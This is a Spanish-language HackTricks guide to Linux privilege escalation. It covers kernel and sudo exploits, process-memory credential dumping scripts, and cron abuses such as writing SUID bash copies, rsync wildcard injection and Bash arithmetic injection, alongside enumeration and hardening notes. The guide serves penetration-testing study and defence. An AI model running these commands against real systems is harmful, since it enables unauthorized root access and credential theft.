# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Escalada de privilegios en Linux

{{#include ../../../banners/hacktricks-training.md}}

Para obtener más contexto general y conocer los flujos de enumeración históricos, consulta g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation y linux-private-i, recursos incluidos en las referencias.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Información del sistema

### <span class="translation-source-anchor" id="os-info"></span>Información del SO

Empecemos por conocer un poco el sistema operativo que se está ejecutando

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Ruta

Si **tienes permisos de escritura en alguna carpeta dentro de la variable `PATH`** , es posible que puedas secuestrar algunas bibliotecas o binarios:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Información del entorno

¿Hay información interesante, contraseñas o claves de API en las variables de entorno?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Exploits del kernel

Comprueba la versión del kernel y si existe algún exploit que pueda usarse para escalar privilegios

La [sección Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) recopila casos de escalada local y enlaces a análisis más detallados del kernel de Linux en Explotación de binarios. Verifica la compilación y la configuración afectadas antes de probar un caso práctico.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Aquí puedes encontrar una buena lista de kernels vulnerables y algunos exploits ya **compilados** : [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) y [exploits de exploitdb](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Otros sitios donde puedes encontrar algunos **exploits compilados**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Para extraer de ese sitio todas las versiones vulnerables del kernel, puedes hacer lo siguiente:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Herramientas que pueden ayudar a buscar exploits del kernel:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (ejecutar EN la víctima; solo comprueba exploits para el kernel 2.x)

Busca siempre **la versión del kernel en Google**; quizá aparezca en algún exploit del kernel y así podrás confirmar que el exploit es válido.

Técnicas adicionales de explotación del kernel:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Escalada de privilegios en Linux: kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Versión de sudo

Según las versiones vulnerables de sudo que aparecen en:

```bash
searchsploit sudo
```

Puedes comprobar si la versión de sudo es vulnerable con este grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Las versiones upstream de sudo **de la 1.9.14 a la 1.9.17** permiten a usuarios locales sin privilegios escalar a root mediante la opción `--chroot` cuando sudo carga `/etc/nsswitch.conf` desde un directorio controlado por el usuario; upstream corrigió este problema en la versión **1.9.17p1**. Comprueba todos los binarios sudo ejecutables con setuid de root en las rutas pertinentes, ya que `sudo -V` solo informa sobre el binario seleccionado por `PATH`. Es posible que los paquetes de la distribución incluyan la corrección mediante un backport sin cambiar la cadena de versión upstream, así que comprueba también el estado del paquete del proveedor. Consulta el [aviso del mantenedor de sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Aquí tienes una [prueba de concepto](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) para explotar esa [vulnerabilidad](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Antes de ejecutar el exploit, asegúrate de que tu versión de `sudo` sea vulnerable y admita la función `chroot`.  

Para obtener más información, consulta el [aviso original sobre la vulnerabilidad](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Elusión de las reglas de sudo basadas en host (CVE-2025-32462)

Las versiones upstream de sudo **de la 1.8.8 a la 1.9.17** pueden evaluar las reglas de sudoers basadas en host usando el **nombre de host proporcionado por el usuario** de `sudo -h <host>` en lugar del **nombre de host real**; upstream corrigió este problema en la versión **1.9.17p1**. El usuario aún debe tener una entrada coincidente en sudoers para el host seleccionado. Revisa también los backports del proveedor y los binarios alternativos de sudo, además de la política local. Consulta el [aviso del mantenedor de sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Versión vulnerable de sudo
- Reglas de sudoers específicas del host (el host no es el nombre de host actual ni `ALL`)

Patrón de sudoers de ejemplo:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Explotación mediante la suplantación del host permitido:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Si la resolución del nombre seleccionado se bloquea, comprueba cómo se resuelve ese nombre en el host. Que un nombre aparezca en un registro o archivo de configuración no significa que pueda resolverse, y normalmente se requieren permisos de escritura privilegiados para modificar `/etc/hosts`.

#### sudo < v1.8.28

Esta [elusión upstream de Runas UID](https://ubuntu.com/security/CVE-2019-14287) requiere una regla efectiva de sudo que permita ejecutar un comando como cualquier usuario con `ALL`, excepto root, como `(ALL, !root) /bin/bash`. Además, quien invoca el comando debe tener permiso para usar esa regla, incluidos los requisitos de autenticación. Consulta el aviso del paquete instalado: los proveedores han incorporado la corrección mediante backports en versiones cuya versión upstream mostrada sigue siendo anterior a la 1.8.28. Una regla `!root` o una versión antigua por sí solas no confirman que el sistema esté expuesto. No pruebes un comando privilegiado durante el reconocimiento pasivo.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Error en la verificación de la firma de dmesg

Consulta **la máquina smasher2 de HTB** para ver un **ejemplo** de cómo se podría explotar esta vulnerabilidad

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Más enumeración del sistema

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Enumera las posibles defensas

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Escape del contenedor

Si estás dentro de un contenedor, empieza por la siguiente sección sobre seguridad de contenedores y luego pasa a las páginas sobre abusos específicos del entorno de ejecución:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Unidades

Comprueba **qué está montado y desmontado**, dónde y por qué. Si hay algo desmontado, podrías intentar montarlo y buscar información privada

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Software útil

Enumera los binarios útiles

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Además, comprueba si **hay algún compilador instalado**. Esto resulta útil si necesitas usar algún exploit del kernel, ya que se recomienda compilarlo en la máquina donde vayas a usarlo (o en una similar)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Software vulnerable instalado

Comprueba **la versión de los paquetes y servicios instalados**. Quizá haya una versión antigua de Nagios (por ejemplo) que pueda explotarse para escalar privilegios…\
Se recomienda comprobar manualmente la versión del software instalado que parezca más sospechoso.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Si tienes acceso SSH a la máquina, también podrías usar **OpenVAS** para buscar software obsoleto y vulnerable instalado en ella.

> [!NOTE] > _Ten en cuenta que estos comandos mostrarán mucha información que en su mayoría será inútil; por eso, se recomiendan aplicaciones como OpenVAS o similares, que comprueban si alguna versión de software instalada es vulnerable a exploits conocidos_

## <span class="translation-source-anchor" id="processes"></span>Procesos

Echa un vistazo a **qué procesos** se están ejecutando y comprueba si alguno tiene **más privilegios de los que debería** (¿quizá un proceso de Tomcat ejecutado por root?).

```bash
ps aux
ps -ef
top -n 1
```

Comprueba siempre si hay [**depuradores de Electron/CEF/Chromium** en ejecución; podrías aprovecharlos para escalar privilegios](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** los detecta buscando el parámetro `--inspect` en la línea de comandos del proceso.\
Comprueba también **tus privilegios sobre los binarios de los procesos**; quizá puedas sobrescribir alguno.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Cadenas de procesos padre-hijo entre usuarios

Que un proceso hijo se ejecute con un **usuario diferente** al de su padre no es automáticamente malicioso, pero sí es una **señal útil para el triaje**. Algunas transiciones son normales (`root` inicia un servicio con un usuario de servicio, los gestores de inicio de sesión crean procesos de sesión), pero las cadenas inusuales pueden revelar envoltorios, herramientas auxiliares de depuración, persistencia o límites de confianza débiles en tiempo de ejecución.

Revisión rápida:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Si encuentras una cadena sorprendente, inspecciona la línea de comandos del proceso padre y todos los archivos que influyan en su comportamiento (`config`, `EnvironmentFile`, scripts auxiliares, directorio de trabajo, argumentos modificables). En varias rutas reales de escalada de privilegios, el proceso hijo no se podía modificar, pero sí la **configuración controlada por el padre** o la cadena de herramientas auxiliares.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Ejecutables eliminados y archivos abiertos eliminados

Los artefactos en tiempo de ejecución suelen seguir siendo accesibles **después de eliminarlos**. Esto resulta útil tanto para escalar privilegios como para recuperar pruebas de un proceso que ya tiene abiertos archivos confidenciales.

Busca ejecutables eliminados:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Si `/proc/<PID>/exe` apunta a `(deleted)`, el proceso sigue ejecutando en memoria la antigua imagen del binario. Es una señal clara que conviene investigar porque:

- el ejecutable eliminado podría contener cadenas interesantes o credenciales
- el proceso en ejecución aún podría exponer descriptores de archivo útiles
- un binario privilegiado eliminado puede indicar manipulación reciente o un intento de borrar rastros

Recopila globalmente los archivos eliminados que siguen abiertos:

```bash
lsof +L1
```

Si encuentras un descriptor interesante, recupéralo directamente:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Esto resulta especialmente valioso cuando un proceso todavía tiene abierto un secreto, un script, una exportación de base de datos o un archivo de indicadores que se haya eliminado.

### <span class="translation-source-anchor" id="process-monitoring"></span>Supervisión de procesos

Puedes usar herramientas como [**pspy**](https://github.com/DominicBreuker/pspy) para supervisar procesos. Esto puede ser muy útil para identificar procesos vulnerables que se ejecutan con frecuencia o cuando se cumplen ciertos requisitos.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon de Linux con sudo

[ProcMon para Linux](https://github.com/microsoft/ProcMon-for-Linux) puede rastrear procesos y llamadas al sistema seleccionados y guardar un registro de SQLite. Si `sudo -l` permite ejecutar sin restricciones un comando `procmon` con capacidad de root, considera si podría observar la entrada o la salida del proceso de otro usuario. Este permiso solo es una pista para revisar: también importan la compatibilidad con el rastreador, la política efectiva y la actividad de un proceso adecuado. Los archivos de seguimiento pueden contener secretos, así que inspecciona cuidadosamente las exportaciones autorizadas y evita recopilar datos de procesos no relacionados.

### <span class="translation-source-anchor" id="process-memory"></span>Memoria de procesos

Algunos servicios de un servidor guardan **credenciales en texto sin cifrar en la memoria**.\
Normalmente necesitarás **privilegios de root** para leer la memoria de procesos que pertenecen a otros usuarios; por eso, esto suele ser más útil cuando ya eres root y quieres descubrir más credenciales.\
Sin embargo, recuerda que **como usuario normal puedes leer la memoria de los procesos que te pertenecen**.

> [!WARNING]
> Ten en cuenta que hoy en día la mayoría de las máquinas **no permiten ptrace de forma predeterminada** , lo que significa que no puedes volcar otros procesos que pertenezcan a tu usuario sin privilegios.
>
> El archivo _**/proc/sys/kernel/yama/ptrace_scope**_ controla la accesibilidad de ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: se pueden depurar todos los procesos, siempre que tengan el mismo UID. Esta es la forma clásica en que funcionaba ptrace.
> - **kernel.yama.ptrace_scope = 1**: solo se puede depurar un proceso padre.
> - **kernel.yama.ptrace_scope = 2**: solo un administrador puede usar ptrace, ya que se requiere la capacidad CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: no se puede rastrear ningún proceso con ptrace. Una vez establecido este valor, es necesario reiniciar para volver a habilitar ptrace.

Un proceso con el mismo UID que desbloquea brevemente una bóveda de contraseñas puede constituir una frontera de credenciales independiente. Si se permite el rastreo, un proceso activo y volcadle puede exponer la contraseña de la bóveda a través de sus llamadas al sistema de entrada o de su memoria, aunque el archivo cifrado de la bóveda siga protegido. `ptrace_scope=0` es solo un requisito previo: también importan las credenciales coincidentes, que el proceso de destino permita volcados, otros módulos de seguridad de Linux y el tiempo de vida del proceso. Para que una entrada de la bóveda sirva para iniciar sesión como root en Unix, hay que comprobar por separado la reutilización de credenciales. La enumeración rutinaria debería informar de la política y de las rutas candidatas de procesos o bóvedas, no capturar entradas ni mostrar secretos. Consulta la [documentación de Yama del kernel](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) y las [comprobaciones de acceso de ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Si tienes acceso a la memoria de un servicio FTP, por ejemplo, podrías obtener el heap y buscar sus credenciales.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Script de GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps y /proc/$pid/mem

Para un ID de proceso determinado, **maps muestra cómo está asignada la memoria dentro del espacio de direcciones virtuales** de ese proceso; también muestra los **permisos de cada región asignada**. El pseudarchivo **mem** **expone la propia memoria del proceso**. A partir del archivo **maps** sabemos qué **regiones de memoria son legibles** y cuáles son sus desplazamientos. Usamos esta información para **buscar una posición en el archivo mem y volcar todas las regiones legibles** en un archivo.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` proporciona acceso a la memoria **física** del sistema, no a la memoria virtual. Se puede acceder al espacio de direcciones virtuales del kernel mediante /dev/kmem.\
Normalmente, `/dev/mem` solo puede ser leído por **root** y el grupo **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump para Linux

ProcDump es una adaptación para Linux de la clásica herramienta ProcDump del conjunto de herramientas Sysinternals para Windows. Consíguela en [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Herramientas

Para volcar la memoria de un proceso, puedes usar:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Puedes eliminar manualmente los requisitos de root y volcar el proceso que te pertenece
- Script A.5 de [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (se requiere root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Credenciales de la memoria de procesos

#### <span class="translation-source-anchor" id="manual-example"></span>Ejemplo manual

Si descubres que el proceso del autenticador está en ejecución:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Puedes volcar el proceso (consulta las secciones anteriores para encontrar distintas formas de volcar la memoria de un proceso) y buscar credenciales en la memoria:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

La herramienta [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) **robará credenciales en texto sin cifrar de la memoria** y de algunos **archivos conocidos**. Necesita privilegios de root para funcionar correctamente.

| Función                                           | Nombre del proceso         |
| ------------------------------------------------- | -------------------- |
| Contraseña de GDM (escritorio de Kali, escritorio de Debian)       | gdm-password         |
| Llavero de GNOME (escritorio de Ubuntu, escritorio de ArchLinux) | gnome-keyring-daemon |
| LightDM (escritorio de Ubuntu)                          | lightdm              |
| VSFTPd (conexiones FTP activas)                   | vsftpd               |
| Apache2 (sesiones HTTP Basic Auth activas)         | apache2              |
| OpenSSH (sesiones SSH activas: uso de sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Búsqueda de expresiones regulares/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Tareas programadas/cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Interfaz de usuario de Crontab (alseambusher) ejecutándose como root: escalada de privilegios mediante programador web

Si un panel web «Crontab UI» (alseambusher/crontab-ui) se ejecuta como root y solo está vinculado a la interfaz de loopback, puedes acceder a él igualmente mediante el reenvío de puertos locales de SSH y crear una tarea con privilegios para escalar privilegios.<sup>[[1]](#references)[[4]](#references)</sup>

Cadena típica
- Detecta el puerto accesible solo desde loopback (p. ej., 127.0.0.1:8000) y el ámbito de Basic Auth mediante `ss -ntlp` / `curl -v localhost:8000`
- Busca credenciales en artefactos operativos:
  - Copias de seguridad/scripts con `zip -P <password>`
  - Unidad de systemd que expone `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Crea el túnel e inicia sesión:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Crea una tarea con privilegios elevados y ejecútala inmediatamente (crea un shell SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Úsalo:
```bash
/tmp/rootshell -p   # root shell
```

Refuerzo de seguridad
- No ejecutes Crontab UI como root; restríngete a un usuario específico y permisos mínimos
- Vincúlalo a localhost y restringe además el acceso mediante firewall/VPN; no reutilices contraseñas
- Evita incluir secretos en archivos de unidad; usa almacenes de secretos o un EnvironmentFile accesible solo por root
- Habilita la auditoría y el registro de ejecuciones de tareas bajo demanda

Comprueba si alguna tarea programada es vulnerable. Quizá puedas aprovecharte de un script ejecutado por root (¿vulnerabilidad de comodines? ¿puedes modificar archivos que usa root? ¿usar enlaces simbólicos? ¿crear archivos específicos en el directorio que usa root?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Si se usa `run-parts`, comprueba qué nombres se ejecutarán realmente:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Esto evita falsos positivos. Un directorio periódico con permisos de escritura solo es útil si el nombre de archivo de tu carga útil coincide con las reglas locales de `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Ruta de cron

Por ejemplo, dentro de _/etc/crontab_ puedes encontrar PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Fíjate en que el usuario «user» tiene permisos de escritura en /home/user_)

Si, en este crontab, el usuario root intenta ejecutar algún comando o script sin establecer la ruta. Por ejemplo: _\* \* \* \* root overwrite.sh_\
Entonces, puedes obtener una shell de root usando:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron: uso de un script con un comodín (inyección de comodines)

Si un script ejecutado por root contiene un «\*» dentro de un comando, podrías aprovecharlo para provocar cosas inesperadas (como una escalada de privilegios). Ejemplo:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Si el comodín va precedido de una ruta como** _**/some/path/\***_ **, no es vulnerable (ni siquiera** _./\*_ **lo es).**

Lee la siguiente página para ver más técnicas de explotación de comodines:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Inyección en la expansión aritmética de Bash en analizadores de registros de cron

La aritmética de Bash puede interpretar texto no confiable como una expresión. En ciertos contextos de Bash vulnerables, un subíndice de matriz dentro de esa expresión puede evaluar una sustitución de comandos. Si un analizador de cron con privilegios introduce texto de registro controlado por un atacante en una comparación aritmética de este tipo, la sustitución puede ejecutarse con la identidad del analizador.<sup>[[22]](#references)</sup> Esto depende de la expresión exacta de Bash y de la versión; una cadena `$(...)0` aislada en una variable expandida no demuestra por sí sola de forma fiable que se vuelva a evaluar.

La entrada también puede proceder de metadatos de archivos u otro campo leído desde una ubicación donde un usuario tenga permiso de escritura. Por ejemplo, un script de limpieza con privilegios que lee la etiqueta `Producer` de una imagen y la compara con `[[ "$producer" -eq "expected" ]]` realiza una comparación aritmética, aunque la variable esté entre comillas. Rastrea la identidad con la que se ejecuta la tarea programada, qué archivos pueden proporcionar la etiqueta, las transformaciones que se realizan antes de la comparación y el comportamiento exacto de Bash. Para etiquetas de texto, usa una comparación de cadenas; para números, valida que la entrada contenga solo dígitos decimales antes de realizar operaciones aritméticas. Consulta las [reglas de aritmética de Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Patrón vulnerable habitual:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Sonda local segura del comportamiento del mecanismo de subíndice de matriz (sin procesos con privilegios ni cambios en archivos):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Rastrea el script programado real y la ruta literal de entrada que abre. Aunque el propio archivo de registro no permita escritura, un usuario que pueda escribir en su directorio padre y recorrerlo quizá pueda reemplazar su entrada de directorio; `namei -l` ayuda a distinguir esos permisos. Una ruta de registro distinta con permisos de escritura, un planificador ilegible o un analizador que nunca evalúe ese campo como aritmética de Bash no demuestran que esta vía sea posible.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Sobrescritura de scripts de cron y enlaces simbólicos

Si **puedes modificar un script cron** ejecutado por root, puedes obtener una shell muy fácilmente:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Si el script ejecutado por root usa un **directorio al que tienes acceso completo**, quizá te resulte útil eliminar esa carpeta y **crear un enlace simbólico a otra carpeta** que sirva un script controlado por ti

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Validación de enlaces simbólicos y gestión más segura de archivos

Al revisar scripts/binarios privilegiados que leen o escriben archivos mediante rutas, verifica cómo se gestionan los enlaces:

- `stat()` sigue un enlace simbólico y devuelve los metadatos del destino.
- `lstat()` devuelve los metadatos del propio enlace.
- `readlink -f` y `namei -l` ayudan a resolver el destino final y muestran los permisos de cada componente de la ruta.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Para quienes se encargan de la defensa o el desarrollo, algunos patrones más seguros contra las trampas con enlaces simbólicos son:

- `O_EXCL` con `O_CREAT`: falla si la ruta ya existe (bloquea enlaces/archivos creados previamente por un atacante).
- `openat()`: opera en relación con un descriptor de archivo de un directorio de confianza.
- `mkstemp()`: crea archivos temporales de forma atómica con permisos seguros.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Binarios cron firmados a medida con cargas útiles modificables
Un usuario normal que puede escribir en el binario exacto que ejecuta un trabajo cron de root puede cruzar una frontera de privilegios, pero una comprobación de firma personalizada puede rechazar un reemplazo sin firmar. En el caso documentado, el ELF propiedad de root tenía el modo `0760`, lo que permitía escribirlo a un miembro de su grupo y ejecutarlo al propietario root. Un seguimiento visible de procesos mostró que `objcopy` extraía `.text_sig` antes de que el trabajo ejecutara el binario; el script de verificación completo no se podía leer.<sup>[[2]](#references)</sup>

El reemplazo que funcionó se firmó con material privado de firma filtrado mediante un firmante ELF. Su [documentación del formato](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) describe una sección de firma derivada de `.text` del ejecutable. No se ha demostrado que añadir únicamente un certificado o una cadena coincidente a `.text_sig` satisfaga el verificador no visible. Comprueba la ruta programada real, los permisos de escritura efectivos, la invocación de root y la política del verificador antes de concluir que un binario firmado modificable es explotable. Una sección `.text_sig` por sí sola es solo una pista para la revisión.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Trabajos cron frecuentes

Puedes supervisar los procesos para buscar aquellos que se ejecutan cada 1, 2 o 5 minutos. Quizá puedas aprovecharlo para escalar privilegios.

